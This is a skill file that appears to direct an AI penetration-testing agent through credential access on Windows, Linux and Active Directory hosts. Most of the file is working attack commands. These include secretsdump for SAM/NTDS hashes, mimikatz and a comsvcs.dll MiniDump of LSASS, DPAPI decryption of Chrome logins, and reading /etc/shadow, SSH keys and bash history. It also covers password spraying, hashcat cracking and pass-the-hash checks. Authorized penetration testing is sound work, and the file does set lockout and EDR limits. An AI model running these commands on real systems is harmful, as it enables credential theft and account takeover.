---
name: credential-access
description: "Invoke this skill when credentials must be extracted from a host or validated across the estate: LSASS/SAM/DPAPI on Windows, shadow/SSH keys on Linux, password spraying, and offline cracking with hashcat. Produces credentials and loot, never plaintext in reports."
phase: [post]
kinds: [host]
technologies: [windows, linux, active-directory]
keywords: [credential access, lsass, sam, dpapi, secretsdump, mimikatz, hashcat, john, password spray, ssh key, shadow]
requires_commands: [impacket]
success_check: "a credential or hash extracted from the host authenticates to a system as its owner"
---

# Credential access

Every credential has a provenance and a scope. Record both: where it came from
(which host, which hive) and where it was verified. An unverified hash is loot,
not access.

## Boundaries

- LSASS dumping is disruptive and heavily monitored. One dump per host, only on
  a host where you already have admin.
- Never spray across the whole estate: one password, one attempt per account,
  and check the lockout policy first.
- Plaintext passwords go to task_credentials (sealed); hashes and keys go to
  task_loot. Never put either in a fact summary or the report body.
- Do not crack hashes on the target host; use the operator's cracking rig.

## Checklist

### 1. Windows: SAM and LSA

    secretsdump.py -sam SAM -security SECURITY -system SYSTEM LOCAL
    secretsdump.py corp.local/admin:'PASSWORD'@HOST -just-dc-ntlm

Local SAM gives local accounts; NTDS.dit gives domain hashes. A DA hash is a
domain-wide credential — record it as loot and verify on one host, not ten.

### 2. LSASS

    mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
    rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump PID lsass.dmp full

Parse the dump offline (pypykatz) rather than running mimikatz on the host when
possible.

### 3. DPAPI and browser secrets

    dpapi::chrome /in:"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data" /unprotect

Requires the user's masterkey; only worth it on a host where that user is the
foothold.

### 4. Linux

    cat /etc/shadow            # only as root
    find / -name id_rsa -o -name id_ed25519 2>/dev/null
    cat ~/.bash_history; grep -r "password" /etc 2>/dev/null

### 5. Spray and crack

    nxc smb HOSTS -u users.txt -p 'Season2026!' --continue-on-success
    hashcat -m 1000 ntlm.txt WORDLIST -r /usr/share/hashcat/rules/best64.rule

### 6. Verify before recording

    nxc smb HOST -u user -H ':HASH'

A successful auth check is what turns loot into a session.

## Evidence

For each credential: source host, extraction command, hash type, verification
host and result. The secret itself stays sealed.

## Stop conditions

- Lockout threshold reached minus one: stop spraying.
- EDR blocks LSASS access: record the block as a fact and stop; do not retry.
- Hash does not crack within the budget: record as uncracked loot and move on.
